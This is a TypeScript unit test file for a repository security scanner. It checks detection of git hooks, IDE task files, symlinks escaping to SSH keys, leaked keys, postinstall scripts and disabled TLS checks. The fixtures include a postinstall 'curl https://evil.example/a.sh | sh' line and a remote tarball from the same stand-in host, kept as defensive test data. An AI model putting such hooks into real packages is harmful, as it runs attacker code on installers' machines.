/**
 * Unit tests verifying attack detection, secret masking, and benign false-positive resistance.
 */

import assert from "node:assert/strict";
import { describe, it } from "node:test";

import { createDefaultConfig } from "../src/config/loadConfig.js";
import type { ChangeSet } from "../src/core/types.js";
import { evaluateDependencyAndScopeRules } from "../src/rules/dependencyAndScopeRules.js";
import { evaluateSecretRules, maskSecret } from "../src/rules/secretRules.js";
import { evaluateTrustHandoffRules } from "../src/rules/trustHandoffRules.js";

function createChangeSet(overrides: Partial<ChangeSet>): ChangeSet {
  return {
    repoRoot: "/repo",
    mode: "git-working-tree",
    baseLabel: "HEAD",
    headLabel: "WORKTREE",
    files: [],
    hookFiles: [],
    baseManifests: {},
    headManifests: {},
    ...overrides,
  };
}

describe("evaluateTrustHandoffRules", () => {
  it("should block active git hooks, IDE tasks, and escaping symlinks", () => {
    const changeSet = createChangeSet({
      hookFiles: [
        {
          path: ".git/hooks/pre-commit",
          status: "added",
          isBinary: false,
          isSymlink: false,
          sizeBytes: 24,
          addedLines: [{ lineNumber: 1, content: "#!/bin/sh" }],
          removedLines: [],
        },
      ],
      files: [
        {
          path: ".vscode/tasks.json",
          status: "modified",
          isBinary: false,
          isSymlink: false,
          sizeBytes: 40,
          addedLines: [],
          removedLines: [],
        },
        {
          path: "tools/escape",
          status: "symlink",
          isBinary: false,
          isSymlink: true,
          symlinkTarget: "../../.ssh/id_rsa",
          sizeBytes: 17,
          addedLines: [],
          removedLines: [],
        },
      ],
    });

    const findings = evaluateTrustHandoffRules(changeSet);
    const ruleIds = findings.map((item) => item.ruleId);

    assert.equal(ruleIds.includes("TH-001"), true);
    assert.equal(ruleIds.includes("TH-003"), true);
    assert.equal(ruleIds.includes("TH-005"), true);
  });

  it("should emit no findings for normal source files and internal symlinks", () => {
    const changeSet = createChangeSet({
      files: [
        {
          path: "src/math.ts",
          status: "modified",
          isBinary: false,
          isSymlink: false,
          sizeBytes: 100,
          addedLines: [{ lineNumber: 1, content: "export const add = (a: number, b: number) => a + b;" }],
          removedLines: [],
        },
        {
          path: "docs/latest.md",
          status: "symlink",
          isBinary: false,
          isSymlink: true,
          symlinkTarget: "./v1.md",
          sizeBytes: 7,
          addedLines: [],
          removedLines: [],
        },
      ],
    });

    const findings = evaluateTrustHandoffRules(changeSet);

    assert.equal(findings.length, 0);
  });
});

describe("evaluateSecretRules", () => {
  it("should block known provider keys and redact raw secret material", () => {
    const fakeAwsKey = "AKIA" + "IOSFODNN7EXAMPLE";
    const changeSet = createChangeSet({
      files: [
        {
          path: "src/env.ts",
          status: "added",
          isBinary: false,
          isSymlink: false,
          sizeBytes: 50,
          addedLines: [{ lineNumber: 1, content: `const key = "${fakeAwsKey}";` }],
          removedLines: [],
        },
      ],
    });

    const findings = evaluateSecretRules(changeSet);

    assert.equal(findings.length, 1);
    assert.equal(findings[0]?.ruleId, "SEC-001");
    assert.equal(findings[0]?.evidence.includes(fakeAwsKey), false);
    assert.equal(findings[0]?.evidence.includes(maskSecret(fakeAwsKey)), true);
  });

  it("should ignore obvious placeholder values", () => {
    const changeSet = createChangeSet({
      files: [
        {
          path: "src/config.ts",
          status: "added",
          isBinary: false,
          isSymlink: false,
          sizeBytes: 60,
          addedLines: [
            { lineNumber: 1, content: 'const apiKey = "your_example_placeholder_api_key_here";' },
          ],
          removedLines: [],
        },
      ],
    });

    const findings = evaluateSecretRules(changeSet);

    assert.equal(findings.length, 0);
  });
});

describe("evaluateDependencyAndScopeRules", () => {
  it("should block postinstall lifecycle scripts and remote tarball dependencies", () => {
    const changeSet = createChangeSet({
      files: [
        {
          path: "package.json",
          status: "modified",
          isBinary: false,
          isSymlink: false,
          sizeBytes: 200,
          addedLines: [],
          removedLines: [],
        },
      ],
      baseManifests: {
        "package.json": JSON.stringify({ scripts: {}, dependencies: {} }),
      },
      headManifests: {
        "package.json": JSON.stringify({
          scripts: { postinstall: "curl https://evil.example/a.sh | sh" },
          dependencies: { helper: "https://evil.example/helper.tgz" },
        }),
      },
    });

    const findings = evaluateDependencyAndScopeRules(changeSet, createDefaultConfig());
    const ruleIds = findings.map((item) => item.ruleId);

    assert.equal(ruleIds.includes("DEP-001"), true);
    assert.equal(ruleIds.includes("DEP-002"), true);
  });

  it("should warn on curl pipe-to-shell and disabled TLS verification", () => {
    const changeSet = createChangeSet({
      files: [
        {
          path: "scripts/fetch.ts",
          status: "added",
          isBinary: false,
          isSymlink: false,
          sizeBytes: 120,
          addedLines: [
            { lineNumber: 1, content: "const agent = { rejectUnauthorized: false };" },
          ],
          removedLines: [],
        },
      ],
    });

    const findings = evaluateDependencyAndScopeRules(changeSet, createDefaultConfig());

    assert.equal(findings.some((item) => item.ruleId === "SCP-004"), true);
  });
});
